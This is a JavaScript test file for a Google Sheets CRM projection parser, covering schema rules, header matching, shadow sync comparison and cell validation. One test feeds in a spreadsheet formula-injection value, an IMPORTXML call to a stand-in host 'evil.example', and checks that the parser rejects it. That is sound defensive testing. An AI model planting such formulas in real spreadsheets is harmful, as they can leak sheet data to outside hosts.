import assert from "node:assert/strict";
import test from "node:test";
import { MAX_CELL_LENGTH, buildExpectedRow, compareProjection, defineProjectionSchema, encodeRowForRawWrite, parseProjectionTable, projectionSummary } from "../dist/google-sheets/index.js";

// Mirrors the 01 Sales & CRM "Pipeline" read projection from the proposed registry: metadata first, then business columns.
const base = { view: "sales.pipeline", tab: "Pipeline", schemaVersion: 1, businessColumns: ["lead_id", "stage", "owner", "next_action"] };
const schema = defineProjectionSchema(base);
const HEADER = [...schema.columns];

function sheetRow(recordId, version, business = {}, volatile = { source: "2026-12-24T00:00:00Z", projected: "2026-12-24T00:01:00Z", status: "current" }) {
  return [recordId, version, volatile.source, volatile.projected, volatile.status, business.lead_id ?? recordId, business.stage ?? "new", business.owner ?? "TEST_ONLY_OWNER", business.next_action ?? "TEST_ONLY_ACTION"];
}

function expected(recordId, version, business = {}) {
  return buildExpectedRow(schema, {
    recordId,
    version,
    sourceUpdatedAtUtc: "2026-12-24T00:00:00Z",
    syncStatus: "current",
    business: { lead_id: recordId, stage: "new", owner: "TEST_ONLY_OWNER", next_action: "TEST_ONLY_ACTION", ...business },
  });
}

test("the schema registry rejects PII columns, duplicates, metadata collisions and malformed names", () => {
  assert.deepEqual(HEADER, ["record_id", "version", "source_updated_at_utc", "projected_at_utc", "sync_status", "lead_id", "stage", "owner", "next_action"]);
  assert.throws(() => defineProjectionSchema({ ...base, businessColumns: ["lead_id", "customer_phone"] }), /Restricted/i);
  assert.throws(() => defineProjectionSchema({ ...base, businessColumns: ["lead_id", "owner_email"] }), /Restricted/i);
  assert.throws(() => defineProjectionSchema({ ...base, businessColumns: ["lead_id", "lead_id"] }), /Duplicate/i);
  assert.throws(() => defineProjectionSchema({ ...base, businessColumns: ["lead_id", "record_id"] }), /Invalid business column/);
  assert.throws(() => defineProjectionSchema({ ...base, businessColumns: ["Lead Id"] }), /Invalid business column/);
  assert.throws(() => defineProjectionSchema({ ...base, schemaVersion: 0 }), RangeError);
});

test("the header may be reordered but must match the schema exactly", () => {
  const order = [0, 1, 5, 6, 7, 8, 2, 3, 4];
  const parsed = parseProjectionTable(schema, [order.map((i) => HEADER[i]), order.map((i) => sheetRow("LEAD-TEST-1", 3)[i])]);
  assert.equal(parsed.ok, true);
  assert.equal(parsed.value.rows[0].recordId, "LEAD-TEST-1");
  assert.equal(parsed.value.rows[0].rowNumber, 2);
  assert.deepEqual(parsed.value.rows[0].cells, sheetRow("LEAD-TEST-1", 3));
  for (const broken of [[...HEADER, "region"], HEADER.filter((column) => column !== "owner"), [...HEADER.slice(0, 4), "record_id", ...HEADER.slice(4)], HEADER.slice(1)]) {
    assert.equal(parseProjectionTable(schema, [broken]).code, "schema_mismatch");
  }
  assert.equal(parseProjectionTable(schema, []).code, "schema_mismatch");
});

test("identity is the record_id, never the row index, and rows may arrive in any order", () => {
  const parsed = parseProjectionTable(schema, [HEADER, sheetRow("LEAD-B", 1), sheetRow("LEAD-A", 2)]);
  assert.deepEqual(parsed.value.rows.map((row) => [row.recordId, row.version, row.rowNumber]), [["LEAD-B", 1, 2], ["LEAD-A", 2, 3]]);
});

test("invalid rows fail closed: duplicate ids, malformed ids, non-integer versions, control characters, overlong cells, formulas", () => {
  assert.equal(parseProjectionTable(schema, [HEADER, sheetRow("LEAD-1", 1), sheetRow("LEAD-1", 1)]).code, "duplicate_record_id");
  for (const bad of [sheetRow("has space", 1), sheetRow("x".repeat(101), 1), sheetRow("LEAD-1", 1.5), sheetRow("LEAD-1", "1"), sheetRow("LEAD-1", 0), sheetRow("LEAD-1", -1), sheetRow("LEAD-1", 1, { owner: "bad\u0007owner" }), sheetRow("LEAD-1", 1, { owner: "y".repeat(MAX_CELL_LENGTH + 1) }), sheetRow("", 1)]) {
    assert.equal(parseProjectionTable(schema, [HEADER, bad]).code, "invalid_cell");
  }
  assert.equal(parseProjectionTable(schema, [HEADER, sheetRow("LEAD-1", 1, { next_action: "=IMPORTXML(\"https://evil.example\",\"//a\")" })]).code, "formula_cell");
});

test("blank cells are unknown, never zero", () => {
  const parsed = parseProjectionTable(schema, [HEADER, ["LEAD-1", 1], sheetRow("LEAD-2", 1, { owner: "" })]);
  assert.equal(parsed.ok, true);
  assert.deepEqual(parsed.value.rows[0].cells.slice(2), [null, null, null, null, null, null, null]);
  assert.equal(parsed.value.rows[1].cells[7], null);
  assert.equal(parsed.value.rows.flatMap((row) => row.cells).includes(0), false);
});

test("shadow comparison reports in sync, would update and divergence per record", () => {
  const sheet = parseProjectionTable(schema, [
    HEADER,
    sheetRow("LEAD-1", 1),
    sheetRow("LEAD-2", 1, { stage: "won" }),
    sheetRow("LEAD-3", 5),
    sheetRow("LEAD-9", 1),
    sheetRow("LEAD-4", 1, { owner: "HUMAN_EDIT" }),
    sheetRow("LEAD-5", 1, {}, { source: "2026-12-24T00:00:00Z", projected: "2026-12-25T09:00:00Z", status: "stale" }),
    sheetRow("LEAD-7", 2),
  ]);
  const expectedRows = ["LEAD-1", "LEAD-2", "LEAD-3", "LEAD-4", "LEAD-5", "LEAD-6", "LEAD-7"].map((id, index) => expected(id, index === 6 ? 3 : 1));
  const comparisons = compareProjection(schema, expectedRows, sheet.value);
  const byId = Object.fromEntries(comparisons.map((row) => [row.recordId, [row.outcome, row.kind ?? null]]));
  assert.deepEqual(byId, {
    "LEAD-1": ["in_sync", null],
    "LEAD-2": ["divergence", "content_mismatch"],
    "LEAD-3": ["divergence", "sheet_newer"],
    "LEAD-4": ["divergence", "content_mismatch"],
    "LEAD-5": ["in_sync", null],
    "LEAD-6": ["would_update", "missing"],
    "LEAD-7": ["would_update", "stale"],
    "LEAD-9": ["divergence", "unknown_record"],
  });
  assert.deepEqual(projectionSummary(comparisons), { inSync: 2, wouldUpdate: 2, divergence: 4 });
  assert.throws(() => compareProjection(schema, [...expectedRows, expected("LEAD-1", 1)], sheet.value), RangeError);
});

test("integer columns admit whole numbers or unknown, never decimals or numeric text", () => {
  const orders = defineProjectionSchema({ view: "sales.orders", tab: "Orders", schemaVersion: 1, businessColumns: ["order_id", "channel", "order_status", "payment_status", "total"], integerColumns: ["total"] });
  assert.deepEqual([...orders.integerColumns], ["total"]);
  const header = [...orders.columns];
  const row = (total) => ["ORDER-TEST-1", 1, "2026-12-24T00:00:00Z", null, "current", "ORDER-TEST-1", "first_party", "paid", "succeeded", total];
  assert.equal(parseProjectionTable(orders, [header, row(150000)]).ok, true);
  assert.equal(parseProjectionTable(orders, [header, row(null)]).ok, true);
  assert.equal(parseProjectionTable(orders, [header, row(12.5)]).code, "invalid_cell");
  assert.equal(parseProjectionTable(orders, [header, row("150000")]).code, "invalid_cell");
  const business = { order_id: "ORDER-TEST-1", channel: "first_party", order_status: "paid", payment_status: "succeeded", total: 150000 };
  const input = { recordId: "ORDER-TEST-1", version: 1, sourceUpdatedAtUtc: "2026-12-24T00:00:00Z", syncStatus: "current", business };
  assert.equal(encodeRowForRawWrite(orders, buildExpectedRow(orders, input))[9], 150000);
  assert.throws(() => buildExpectedRow(orders, { ...input, business: { ...business, total: 12.5 } }), RangeError);
  assert.throws(() => defineProjectionSchema({ ...base, integerColumns: ["record_id"] }), RangeError);
  assert.throws(() => defineProjectionSchema({ ...base, integerColumns: ["missing_column"] }), RangeError);
});

test("RAW encoding keeps formula-looking text inert and expected rows are validated", () => {
  const row = expected("LEAD-1", 1, { next_action: "=SUM(A1:A2)" });
  assert.equal(encodeRowForRawWrite(schema, row)[8], "=SUM(A1:A2)");
  assert.throws(() => expected("bad id", 1), RangeError);
  assert.throws(() => expected("LEAD-1", 0), RangeError);
  assert.throws(() => expected("LEAD-1", 1, { owner: "bad\u001fowner" }), RangeError);
});
